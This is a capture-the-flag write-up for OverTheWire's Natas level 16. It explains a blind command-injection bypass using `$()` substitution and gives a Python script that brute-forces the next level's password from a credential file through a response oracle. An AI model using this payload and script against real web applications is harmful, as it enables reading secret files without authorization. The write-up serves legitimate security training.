# Natas 16 → Level 17

## Level Task
Find the Natas 17 password. This level is similar to previous command-injection levels but doesn't hand back the password directly.

## My Understanding
Most command-separator symbols are blocked, but `$()` (bash command substitution) still works. Submitting a payload like `$(grep <char> /etc/natas_webpass/natas17)test` lets us use the presence/absence of the word "test" in the output as a true/false oracle: if `<char>` exists somewhere in the password file, the `grep` output becomes non-empty and gets concatenated before "test", hiding the literal word "test" from the results.

## Solution
```python
import requests
from requests.auth import HTTPBasicAuth

auth = HTTPBasicAuth('natas16', '[CURRENT-LEVEL_PASSWORD]')

filteredchars = ''
passwd = ''
allchars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
for char in allchars:
    r = requests.get('http://natas16.natas.labs.overthewire.org/?needle=$(grep '+ char + ' /etc/natas_webpass/natas17)test', auth=auth)

    if 'test' not in r.text:
        filteredchars = filteredchars + char
        print(filteredchars)

for i in range(32):
    for char in filteredchars:
        r = requests.get('http://natas16.natas.labs.overthewire.org/?needle=$(grep ^'+ passwd + char + ' /etc/natas_webpass/natas17)test', auth=auth)

        if 'test' not in r.text:
            passwd = passwd + char
            print(passwd)
            break
```

## Command Breakdown
- `import requests` / `from requests.auth import HTTPBasicAuth` — HTTP client and auth helper imports.
- `auth = HTTPBasicAuth(...)` — credentials for the current level.
- `filteredchars = ''` / `passwd = ''` — accumulators for which characters appear in the password and the password itself.
- `allchars = '...'` — the full candidate character set to test.
- `for char in allchars:` — first pass: determine which individual characters appear anywhere in the password file.
- `r = requests.get('...$(grep '+char+' ...)test', auth=auth)` — sends a request where `grep <char>` searches the password file; if `char` is found, `grep`'s output replaces the empty string before "test", hiding the literal word "test".
- `if 'test' not in r.text:` — if "test" is missing from the response, that character exists in the password file.
- `filteredchars = filteredchars + char` — adds confirmed characters to the reduced candidate set.
- `for i in range(32):` — second pass: reconstruct the password position by position (up to 32 characters).
- `for char in filteredchars:` — only tries characters already known to appear somewhere in the password (optimization).
- `r = requests.get('...$(grep ^'+passwd+char+' ...)test', auth=auth)` — tests whether the password starts with the characters found so far plus this new candidate character (`^` anchors to the start of the line).
- `if 'test' not in r.text:` — a hidden "test" means the prefix matched so far.
- `passwd = passwd + char` / `break` — appends the confirmed character and moves to the next position.

## Key Takeaways
- Blacklisting most shell metacharacters but missing `$()` still leaves full command substitution available.
- Reducing the character search space first (filtering to characters that appear anywhere) significantly speeds up positional brute-forcing.
- Output-presence/absence (not just boolean messages) can also serve as a blind-injection oracle.